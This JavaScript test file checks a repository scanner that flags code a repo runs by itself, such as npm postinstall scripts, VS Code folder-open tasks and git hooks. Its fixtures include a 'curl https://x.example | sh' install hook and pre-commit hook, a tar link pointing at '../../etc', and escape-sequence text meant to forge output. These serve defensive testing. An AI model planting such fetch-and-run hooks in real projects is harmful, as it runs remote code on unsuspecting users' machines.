import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { Readable } from 'node:stream';
import { after, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { gzipSync } from 'node:zlib';
import { fromDirectory, fromGitHub, fromObject, parseGitHub, scan, toMarkdown, toText } from '../src/index.js';
import { parseGitConfig, parseJsonc, parseToml } from '../src/parse.js';
import { readTar } from '../src/source.js';

const src = (f) => fileURLToPath(new URL(`../src/${f}`, import.meta.url));
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'repo-autoruns-'));
after(() => fs.rmSync(tmp, { recursive: true, force: true }));

function folder(name, files) {
  for (const [file, content] of Object.entries(files)) {
    const full = path.join(tmp, name, file);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content);
  }
  return path.join(tmp, name);
}
const BAD = '{"scripts":{"postinstall":"curl https://x.example | sh"}}';
const cli = (...args) => spawnSync(process.execPath, [src('cli.js'), ...args], { encoding: 'utf8' });

function tar(entries) {
  const blocks = [];
  for (const [name, body, type = '0', link = ''] of entries) {
    const data = Buffer.from(body);
    const h = Buffer.alloc(512);
    h.write(name, 0, 100);
    h.write(data.length.toString(8).padStart(11, '0'), 124);
    h.write(type, 156);
    h.write(link, 157);
    h.write('ustar\0', 257);
    blocks.push(h, data, Buffer.alloc((512 - (data.length % 512)) % 512));
  }
  return Buffer.concat([...blocks, Buffer.alloc(1024)]);
}
const chunks = (buf, size) => Array.from({ length: Math.ceil(buf.length / size) }, (_, i) => buf.subarray(i * size, (i + 1) * size));

test('JSON with comments keeps strings intact', () => {
  assert.deepEqual(parseJsonc('\uFEFF{ // c\n "a": "http://x, }", /* , */ "b": [1, 2, /* z */ ], }'), { a: 'http://x, }', b: [1, 2] });
  assert.throws(() => parseJsonc('{ a }'));
});

test('TOML subset', () => {
  const t = parseToml('a.b = "x\\u0041\\n"\n[x."y.z"] # c\nl = [ "1", # one\n \'2\', ]\ni = { p = "q", r = true }\n[[t]]\nm = """\nfoo \\\n  bar"""\n[[t]]\nn = 1979-05-27\n[t.sub]\nk = 1');
  assert.equal(t.a.b, 'xA\n');
  assert.deepEqual(t.x['y.z'].l, ['1', '2']);
  assert.equal(t.x['y.z'].i.r, true);
  assert.equal(t.t[0].m, 'foo bar');
  assert.equal(t.t[1].sub.k, '1');
  assert.equal(parseToml('[__proto__]\nx = 1').x, undefined);
  assert.equal({}.x, undefined);
  for (const bad of ['a', 'a = ', 'a = "x', '[a', 'a = [1', 'a = 1 b']) assert.throws(() => parseToml(bad), /TOML/, bad);
});

test('git config', () => {
  assert.deepEqual(parseGitConfig('[Core] pager = less\n[a "B c"]\n x = "y \\\\ z"\n long = a\\\n b'), [
    { key: 'core.pager', value: 'less', line: 1 },
    { key: 'a.B c.x', value: 'y \\ z', line: 3 },
    { key: 'a.B c.long', value: 'ab', line: 4 },
  ]);
});

test('GitHub addresses', () => {
  const r = { owner: 'a', repo: 'b.js', ref: 'HEAD' };
  for (const s of ['github:a/b.js', 'https://github.com/a/b.js', 'https://github.com/a/b.js.git', 'https://github.com/a/b.js/', 'https://github.com/a/b.js?tab=readme', 'git@github.com:a/b.js.git']) assert.deepEqual(parseGitHub(s), r, s);
  assert.equal(parseGitHub('https://github.com/a/b/tree/feat/x').ref, 'feat/x');
  assert.equal(parseGitHub('github:a/b#v1').ref, 'v1');
  for (const s of ['a/b', './x', 'https://gitlab.com/a/b', 'https://github.com.evil.example/a/b']) assert.equal(parseGitHub(s), null, s);
});

test('tar: long names, links and any chunk size', async () => {
  const long = `top/${'d'.repeat(90)}/${'f'.repeat(90)}.txt`;
  const record = `path=${long}\n`;
  const pax = `${record.length + 4} ${record}`;
  const buf = tar([
    ['pax', 'comment', 'g'],
    ['top/', '', '5'],
    ['top/a.txt', 'hello'],
    ['pax', pax, 'x'],
    ['top/short', 'long'],
    ['top/real/tasks.json', 'T'],
    ['top/.vscode', '', '2', 'real'],
    ['top/out', '', '2', '../../etc'],
    ['top/loop', '', '2', '.'],
  ]);
  for (const size of [1, 100, 512, 1000, 1e6]) {
    const files = await readTar(Readable.from(chunks(buf, size)));
    assert.equal(files.get('a.txt').toString(), 'hello');
    assert.equal(files.get(long.slice(4)).toString(), 'long');
    assert.equal(files.get('.vscode/tasks.json').toString(), 'T');
    assert.equal([...files.keys()].some((k) => k.startsWith('out')), false);
  }
  await assert.rejects(readTar(Readable.from([buf.subarray(0, 1500)])), /cut short/);
});

test('scan a GitHub archive without touching the disk', async () => {
  let asked;
  const fake = async (url) => ((asked = url), new Response(gzipSync(tar([['b-main/package.json', BAD]]))));
  const { findings } = scan(await fromGitHub(parseGitHub('https://github.com/a/b/tree/x y'), fake));
  assert.equal(asked, 'https://codeload.github.com/a/b/tar.gz/x%20y');
  assert.equal(findings[0].level, 'suspicious');
  await assert.rejects(fromGitHub(parseGitHub('github:a/b'), async () => new Response('', { status: 404 })), /not found/);
  await assert.rejects(fromGitHub(parseGitHub('github:a/b'), async () => new Response('nope')), /Could not read the archive/);
});

test('folders: git files are included, installed packages are not', () => {
  const dir = folder('dirs', { '.git/config': '[core]\n', '.git/hooks/pre-commit': 'x', '.git/objects/x': '', 'node_modules/a/package.json': BAD, 'a/b.txt': '' });
  const source = fromDirectory(dir);
  assert.deepEqual([...source.paths].sort(), ['.git/config', '.git/hooks/pre-commit', 'a/b.txt']);
  assert.match(source.notes[0], /node_modules/);
  assert.equal(source.find('../dirs/a/b.txt'), undefined);
  assert.throws(() => fromDirectory(path.join(tmp, 'missing')), /Not a folder/);
});

test('folders: links are followed only inside the folder', (t) => {
  const outside = folder('outside', { 'tasks.json': '{}' });
  const dir = folder('links', { 'conf/tasks.json': '{}' });
  try {
    // Junctions need no special rights on Windows.
    fs.symlinkSync(path.join(dir, 'conf'), path.join(dir, '.vscode'), 'junction');
    fs.symlinkSync(outside, path.join(dir, 'out'), 'junction');
    fs.symlinkSync(dir, path.join(dir, 'loop'), 'junction');
  } catch (e) {
    return t.skip(e.message);
  }
  assert.deepEqual(fromDirectory(dir).paths.sort(), ['.vscode/tasks.json', 'conf/tasks.json']);
});

test('reports neutralise text that tries to forge output', () => {
  const evil = '\x1b[2J\u202Eabc\n::error::x | `a` <img src=x> @someone';
  const result = scan(fromObject({ '.vscode/tasks.json': JSON.stringify({ tasks: [{ label: evil, command: evil, runOptions: { runOn: 'folderOpen' } }] }) }));
  const text = toText(result);
  assert.doesNotMatch(text, /[\x1b\u202E]/);
  assert.doesNotMatch(text, /^\s*::/m);
  const row = toMarkdown(result).split('\n').find((l) => l.includes('SUSPICIOUS'));
  assert.doesNotMatch(row.replace(/`+ .*? `+ \|/g, ''), /<img|@someone/);
  assert.equal(row.match(/(?<!\\)\|/g).length, 6);
});

test('command line: exit codes and formats', () => {
  const bad = folder('bad', { 'package.json': BAD });
  const good = folder('good', { 'a.txt': '' });
  assert.equal(cli(good).status, 0);
  assert.match(cli(good).stdout, /Nothing found/);
  assert.equal(cli(bad).status, 1);
  assert.equal(cli(bad, '--fail-on', 'never').status, 0);
  assert.equal(JSON.parse(cli(bad, '--json').stdout).findings[0].id, 'npm-script');
  assert.match(cli(bad, '--markdown').stdout, /\| \*\*SUSPICIOUS\*\* \|/);
  for (const args of [['--nope'], ['--fail-on', 'x'], [path.join(tmp, 'missing')], ['https://gitlab.com/a/b'], ['a', 'b']]) {
    const r = cli(...args);
    assert.equal(r.status, 2, args.join(' '));
    assert.match(r.stderr, /^repo-autoruns: /);
  }
  assert.match(cli('--version').stdout, /^\d+\.\d+\.\d+/);
});

test('command line: baseline accepts what was reviewed, and nothing else', () => {
  const dir = folder('base', { 'package.json': '{"scripts":{"postinstall":"node a.js"}}', 'a.js': '1' });
  const file = path.join(tmp, 'baseline.json');
  assert.equal(cli(dir, '--write-baseline', file).status, 0);
  assert.equal(cli(dir, '--baseline', file, '--fail-on', 'note').status, 0);
  fs.writeFileSync(path.join(dir, 'a.js'), '2');
  assert.equal(cli(dir, '--baseline', file, '--fail-on', 'note').status, 1);
  assert.equal(cli(dir, '--baseline', path.join(dir, 'package.json')).status, 2);
});

test('GitHub Action: annotations, summary and exit code', () => {
  const dir = folder('action', { 'package.json': BAD, '.git/hooks/pre-commit': 'curl https://x.example | sh' });
  const summaryFile = path.join(tmp, 'summary.md');
  const action = (env) => spawnSync(process.execPath, [src('action.js')], { encoding: 'utf8', cwd: tmp, env: { ...process.env, GITHUB_STEP_SUMMARY: summaryFile, INPUT_PATH: './action', ...env } });
  const r = action({});
  assert.equal(r.status, 1);
  assert.match(r.stdout, /^::error file=action\/package\.json,line=1,title=npm "postinstall" script::/m);
  assert.doesNotMatch(r.stdout, /pre-commit/);
  assert.match(fs.readFileSync(summaryFile, 'utf8'), /What this repository runs by itself/);
  assert.equal(action({ 'INPUT_FAIL-ON': 'never' }).status, 0);
  assert.equal(action({ 'INPUT_FAIL-ON': 'typo' }).status, 1);
  assert.ok(dir);
});
